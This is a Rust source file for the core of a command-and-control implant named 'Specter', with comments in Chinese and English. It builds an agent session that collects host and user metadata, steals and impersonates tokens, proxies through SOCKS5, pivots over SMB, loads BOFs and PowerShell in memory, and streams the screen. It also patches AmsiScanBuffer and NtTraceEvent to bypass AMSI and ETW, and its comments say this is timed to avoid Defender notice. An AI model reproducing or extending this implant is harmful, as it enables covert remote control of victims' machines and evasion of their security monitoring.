//! Core agent logic: init handshake and callback loop.

use tracing::{debug, info, warn};

use std::collections::HashMap;
use std::time::{Duration, Instant};

/// 热交互突发窗口（秒）：收到非空任务后的前 10 秒内降到 `HOT_INTERACTIVE_SLEEP_MS`，
/// 让交互终端与文件浏览响应接近实时。
pub(super) const HOT_INTERACTIVE_WINDOW: Duration = Duration::from_secs(10);
/// 热交互窗口内的极速回连间隔（毫秒）。
pub(super) const HOT_INTERACTIVE_SLEEP_MS: u64 = 80;
/// 交互式突发窗口（秒）：10~30 秒平滑回落到 `INTERACTIVE_SLEEP_MS`，30 秒后恢复基线休眠。
pub(super) const INTERACTIVE_BURST_WINDOW: Duration = Duration::from_secs(30);
/// 交互式温窗口内的回连间隔（毫秒）。
pub(super) const INTERACTIVE_SLEEP_MS: u64 = 300;
/// 文件上传或下载进行中的极速回连间隔（毫秒），消除大文件分块之间的空闲等待。
pub(super) const ACTIVE_TRANSFER_SLEEP_MS: u64 = 20;

use crate::metadata::{
    base_address, domain_name, hostname, is_elevated, local_ip, os_build, os_major, os_minor,
    os_service_pack, process_ppid, process_tid, username,
};

use crate::bypass::BypassEngine;
use crate::coffeeldr::{self, BofOutputQueue};
use crate::config::{AmsiEtwMode, SpecterConfig};
use crate::dispatch::{MemFileStore, PsScriptStore};
use crate::download::DownloadTracker;
use crate::ecdh::EcdhSession;
use crate::error::SpecterError;
use crate::job::JobStore;
use crate::pivot::PivotState;
use crate::protocol::AgentMetadata;
use crate::socket::SocketState;
use crate::token::TokenVault;
use crate::transport::FallbackTransport;

mod ecdh_loop;
pub(crate) mod kcp_channels;
pub(crate) mod kcp_push;
mod pivot_bridge;
mod run_loop;
mod screen_bridge;
mod screen_udp;
pub(crate) mod screen_udp_kcp;
mod session_recovery;
mod working_hours;

/// Running state of a Specter agent session.
#[derive(Debug)]
pub struct SpecterAgent {
    pub(super) agent_id: u32,
    pub(super) config: SpecterConfig,
    pub(super) transport: FallbackTransport,
    /// Native Wire v3 头部的单调 seq（从 1 开始，每个请求递增）。
    callback_seq: u64,
    /// Token vault for impersonation/steal/make operations.
    pub(super) token_vault: TokenVault,
    /// Active file downloads being streamed back to the teamserver.
    pub(super) downloads: DownloadTracker,
    /// KCP 回调待发队列。
    ///
    /// 下载包优先走 KCP 2515；发送窗口不足时整条暂存在这里，等下一拍重试。
    /// 用独立队列而不是直接丢包，是因为下载数据必须按 WRITE / CLOSE 顺序到达。
    pub(super) kcp_push: kcp_push::KcpPushQueue,
    /// In-memory file staging area for `CommandMemFile` chunks.
    pub(super) mem_files: MemFileStore,
    /// Socket state for SOCKS5 proxy and reverse port forwarding.
    socket_state: SocketState,
    /// Pivot state for SMB pivot chain relay.
    pivot_state: PivotState,
    /// Job store for tracking background BOF threads and processes.
    pub(super) job_store: JobStore,
    /// Shared queue for callbacks produced by background BOF threads.
    pub(super) bof_output_queue: BofOutputQueue,
    /// In-memory PowerShell script store for `CommandPsImport`.
    pub(super) ps_scripts: PsScriptStore,
    /// 当前屏幕推流管道；None 表示未推流。
    ///
    /// 只在 Windows 构建存在：DXGI / Media Foundation 都是 Win32 COM 接口。
    #[cfg(windows)]
    pub(super) screen_stream: Option<crate::screen::ScreenStreamer>,
    /// 启动推流时收到的请求 ID，回填到每个 2590 回调头。
    ///
    /// 服务端不依赖该值，仅用于让同一次推流的帧在抓包里可以归组。
    #[cfg(windows)]
    pub(super) screen_request_id: u32,
    /// 连续推流失败次数；达到阈值自动停流，避免日志与 CPU 空转。
    #[cfg(windows)]
    pub(super) screen_error_streak: u32,
    /// 屏幕 UDP 发端通道；`None` 表示尚未启动推流或 UDP 建链失败（自动退回 2590 回调）。
    ///
    /// 生命周期由 `screen_bridge` 持有：2590 启动成功后创建，停止命令或推流管道销毁时置回 `None`。
    #[cfg(windows)]
    pub(in crate::agent) screen_udp: Option<screen_udp::ScreenUdpTransport>,
    /// 屏幕 UDP 独立推流线程句柄；`Some` 表示已由专用 OS 线程接管采集/编码/UDP 收发。
    ///
    /// 脱离主循环后，HTTP `checkin`/`get_job`、终端命令和文件下载不再打断 60/90 fps 节拍。
    #[cfg(windows)]
    pub(in crate::agent) screen_worker: Option<screen_bridge::ScreenWorkerHandle>,
    /// 2590 命令显式下发的目标帧率（1..=120）；`None` 时走环境变量或默认值。
    #[cfg(windows)]
    pub(super) screen_target_fps: Option<u32>,
    /// 2590 命令显式下发的最大输出高度（像素，如 1080/720）；`None` 表示原生分辨率。
    #[cfg(windows)]
    pub(super) screen_max_height: Option<u32>,
    /// 2590 命令显式下发的显示器下标（0=主屏，1..N=副屏）。
    #[cfg(windows)]
    pub(super) screen_monitor_index: u8,
    /// Active ECDH session when `listener_pub_key` is set in config.
    ///
    /// When `Some`, all post-registration traffic uses AES-256-GCM session
    /// packets instead of the legacy Demon AES-CTR wire format.
    pub(super) ecdh_session: Option<EcdhSession>,
    /// 最近一次收到非空业务任务的单调时钟时刻；用于 30 秒交互式自适应加速。
    pub(super) last_task_at: Option<Instant>,
}

impl SpecterAgent {
    /// Create a new agent with a random ID and fresh crypto material.
    pub fn new(config: SpecterConfig) -> Result<Self, SpecterError> {
        config.validate()?;

        let agent_id = rand::random::<u32>() | 1; // ensure non-zero
        let transport = FallbackTransport::new(&config)?;

        info!(agent_id = format_args!("0x{agent_id:08X}"), "agent initialized");

        Ok(Self {
            agent_id,
            config,
            transport,
            callback_seq: 1,
            token_vault: TokenVault::new(),
            downloads: DownloadTracker::new(),
            kcp_push: kcp_push::KcpPushQueue::new(),
            mem_files: HashMap::new(),
            socket_state: SocketState::new(),
            pivot_state: PivotState::new(),
            job_store: JobStore::new(),
            bof_output_queue: coffeeldr::new_bof_output_queue(),
            ps_scripts: PsScriptStore::new(),
            #[cfg(windows)]
            screen_stream: None,
            #[cfg(windows)]
            screen_request_id: 0,
            #[cfg(windows)]
            screen_error_streak: 0,
            #[cfg(windows)]
            screen_udp: None,
            #[cfg(windows)]
            screen_worker: None,
            #[cfg(windows)]
            screen_target_fps: None,
            #[cfg(windows)]
            screen_max_height: None,
            #[cfg(windows)]
            screen_monitor_index: 0,
            ecdh_session: None,
            last_task_at: None,
        })
    }

    /// 注册成功后按配置应用 AMSI / ETW 绕过。
    ///
    /// 时机与 Archon 对齐：先完成首次注册，再改宿主进程的 `AmsiScanBuffer` /
    /// `NtTraceEvent`。启动即加载 `amsi.dll` 更容易被 Defender 注意到。
    /// 补丁失败只记录警告，不中断主循环——绕过是增强项，不该让植入体失联。
    fn apply_amsi_etw_bypass(&self) {
        match self.config.amsi_etw_mode {
            // 操作员显式关闭，或 profile 没配：不动宿主进程。
            AmsiEtwMode::None => {}
            AmsiEtwMode::Patch => {
                // BypassEngine 只保存“原始字节”用于将来 restore；drop 本身不会
                // 撤销补丁，因此进程级补丁在整个 agent 生命周期内持续生效。
                let mut engine = BypassEngine::new();
                match engine.apply() {
                    Ok(count) => info!(count, "AMSI/ETW 内存补丁已应用"),
                    Err(error) => warn!(%error, "AMSI/ETW 内存补丁失败，agent 继续运行"),
                }
            }
            // 硬件断点是线程级方案：不能在启动线程上打点，否则只影响主循环。
            // 真正的安装发生在每次 execute-assembly 的工作线程（dotnet 模块）。
            AmsiEtwMode::Hwbp => {
                info!("AMSI/ETW 硬件断点模式：将在每次 execute-assembly 时按线程安装");
            }
        }
    }

    /// Collect metadata about the current host environment.
    pub fn collect_metadata(&self) -> AgentMetadata {
        AgentMetadata {
            hostname: hostname(),
            username: username(),
            domain_name: domain_name(),
            internal_ip: local_ip(),
            process_path: std::env::current_exe()
                .map(|p| p.display().to_string())
                .unwrap_or_default(),
            process_pid: std::process::id(),
            process_tid: process_tid(),
            process_ppid: process_ppid(),
            process_arch: if cfg!(target_arch = "x86_64") { 2 } else { 1 },
            elevated: is_elevated(),
            base_address: base_address(),
            os_major: os_major(),
            os_minor: os_minor(),
            os_product_type: 1,
            os_service_pack: u32::from(os_service_pack()),
            os_build: os_build(),
            os_arch: if cfg!(target_arch = "x86_64") { 9 } else { 0 },
            sleep_delay: (self.config.sleep_delay_ms + 500) / 1000,
            sleep_jitter: self.config.sleep_jitter,
            kill_date: self.config.kill_date.map_or(0, |kd| kd as u64),
            working_hours: self.config.working_hours.unwrap_or(0),
        }
    }

    /// 尝试用 KCP 把待发队列排空；返回停止原因。
    ///
    /// 下载回调每轮先调用一次：上一拍因窗口不足留下的包必须比新生成的数据
    /// 更早发出，否则 core 会先收到 CLOSE 再收到 WRITE，文件直接残缺。
    ///
    /// 返回 [`DrainStop::NoSession`] 时，调用方必须把队列里剩下的条目按序
    /// 改走加密 HTTP 回落——此时新数据已经发不了 KCP，旧条目若还留在队列里
    /// 等重连，就会排到新数据后面落地，同样让 core 收到错位的文件内容。
    ///
    /// screen_udp 只在 Windows 构建存在；非 Windows 上队列永远为空，
    /// 直接返回 [`DrainStop::Drained`]，调用方无需区分平台。
    pub(super) fn flush_kcp_push(&mut self) -> kcp_push::DrainStop {
        // 排空前后的积压条数只为排障：能看出「为什么这一轮还在堵」。
        let queued_before = self.kcp_push.len();
        #[cfg(windows)]
        {
            // 优先走独立推流线程持有的共享 KCP 会话，其次走内联 `screen_udp`；
            // 两者都不存在时按需建立独立实时通道，再排空积压回调。
            if self.screen_worker.as_ref().is_none_or(|w| !w.is_alive())
                && self.screen_udp.is_none()
                && !self.kcp_push.is_empty()
            {
                let _ = self.ensure_realtime_transport();
            }
            let stop = if let Some(worker) = self.screen_worker.as_ref().filter(|w| w.is_alive()) {
                self.kcp_push.drain(|channel, request_id, payload| {
                    worker.send_kcp_channel(channel, request_id, payload)
                })
            } else if let Some(udp) = self.screen_udp.as_mut() {
                self.kcp_push.drain(|channel, request_id, payload| {
                    udp.send_kcp_channel(channel, request_id, payload)
                })
            } else if self.kcp_push.is_empty() {
                kcp_push::DrainStop::Drained
            } else {
                kcp_push::DrainStop::NoSession
            };
            if stop != kcp_push::DrainStop::Drained || queued_before > 0 {
                debug!(
                    queued_before,
                    queued_after = self.kcp_push.len(),
                    ?stop,
                    "KCP 待发回调排空结果"
                );
            }
            stop
        }
        #[cfg(not(windows))]
        {
            // 非 Windows 没有屏幕 UDP，正常不会有包入队；非空只可能是接线错了。
            if queued_before > 0 {
                debug!(queued = queued_before, "非 Windows 构建出现 KCP 待发回调，队列不会排空");
            }
            kcp_push::DrainStop::Drained
        }
    }

    /// 记录一次非空业务任务到达，开启或刷新 30 秒交互式快速心跳窗口。
    pub(super) fn mark_interactive_activity(&mut self) {
        self.last_task_at = Some(Instant::now());
    }

    /// 计算当前应生效的交互/传输加速睡眠上限（毫秒）；空闲时返回 `None` 走配置基线。
    ///
    /// 三档平滑回落：
    /// 1. 有活跃文件上传（`mem_files` 非空）或下载（`downloads` 非空）→ 20 ms；
    /// 2. 收到真实任务 10 秒内（热交互）→ 80 ms；
    /// 3. 收到真实任务 10~30 秒内（温交互）→ 300 ms。
    pub(super) fn adaptive_sleep_cap_ms(&self) -> Option<u64> {
        if !self.downloads.is_empty() || !self.mem_files.is_empty() {
            return Some(ACTIVE_TRANSFER_SLEEP_MS);
        }
        let elapsed = self.last_task_at?.elapsed();
        if elapsed < HOT_INTERACTIVE_WINDOW {
            Some(HOT_INTERACTIVE_SLEEP_MS)
        } else if elapsed < INTERACTIVE_BURST_WINDOW {
            Some(INTERACTIVE_SLEEP_MS)
        } else {
            None
        }
    }

    /// Return the agent ID.
    #[must_use]
    pub fn agent_id(&self) -> u32 {
        self.agent_id
    }

    /// Return the next sequence number that will be used in the next callback packet.
    #[must_use]
    pub fn callback_seq(&self) -> u64 {
        self.callback_seq
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn agent_creation_succeeds() {
        let config = SpecterConfig::default();
        let agent = SpecterAgent::new(config);
        assert!(agent.is_ok());
        let agent = agent.expect("already checked");
        assert_ne!(agent.agent_id(), 0);
    }

    #[test]
    fn agent_metadata_has_correct_arch_on_x86_64() {
        let config = SpecterConfig::default();
        let agent = SpecterAgent::new(config).expect("agent");
        let meta = agent.collect_metadata();
        if cfg!(target_arch = "x86_64") {
            assert_eq!(meta.process_arch, 2);
            assert_eq!(meta.os_arch, 9);
        }
    }

    #[test]
    fn collect_metadata_converts_sleep_delay_ms_to_seconds() {
        let config = SpecterConfig { sleep_delay_ms: 10_000, ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent creation");
        let metadata = agent.collect_metadata();
        assert_eq!(metadata.sleep_delay, 10, "10000 ms should be reported as 10 seconds");
    }

    #[test]
    fn collect_metadata_rounds_sub_second_sleep_delay_to_nearest() {
        let config_500 = SpecterConfig { sleep_delay_ms: 500, ..Default::default() };
        let agent_500 = SpecterAgent::new(config_500).expect("agent creation");
        assert_eq!(agent_500.collect_metadata().sleep_delay, 1, "500 ms should round to 1 s");

        let config_499 = SpecterConfig { sleep_delay_ms: 499, ..Default::default() };
        let agent_499 = SpecterAgent::new(config_499).expect("agent creation");
        assert_eq!(agent_499.collect_metadata().sleep_delay, 0, "499 ms should round to 0 s");

        let config_1499 = SpecterConfig { sleep_delay_ms: 1_499, ..Default::default() };
        let agent_1499 = SpecterAgent::new(config_1499).expect("agent creation");
        assert_eq!(agent_1499.collect_metadata().sleep_delay, 1, "1499 ms should round to 1 s");

        let config_1500 = SpecterConfig { sleep_delay_ms: 1_500, ..Default::default() };
        let agent_1500 = SpecterAgent::new(config_1500).expect("agent creation");
        assert_eq!(agent_1500.collect_metadata().sleep_delay, 2, "1500 ms should round to 2 s");
    }

    #[test]
    fn collect_metadata_includes_kill_date_from_config() {
        let config = SpecterConfig { kill_date: Some(1_893_456_000), ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent creation");
        let metadata = agent.collect_metadata();
        assert_eq!(metadata.kill_date, 1_893_456_000);
    }

    #[test]
    fn collect_metadata_includes_working_hours_from_config() {
        let wh = ((1_u32 << 22)
            | ((9_u32 & 0b01_1111) << 17)
            | ((0_u32 & 0b11_1111) << 11)
            | ((17_u32 & 0b01_1111) << 6)
            | (0_u32 & 0b11_1111)) as i32;
        let config = SpecterConfig { working_hours: Some(wh), ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent creation");
        let metadata = agent.collect_metadata();
        assert_eq!(metadata.working_hours, wh);
    }

    #[test]
    fn callback_seq_starts_at_one() {
        let agent = SpecterAgent::new(SpecterConfig::default()).expect("agent");
        assert_eq!(agent.callback_seq(), 1);
    }
}
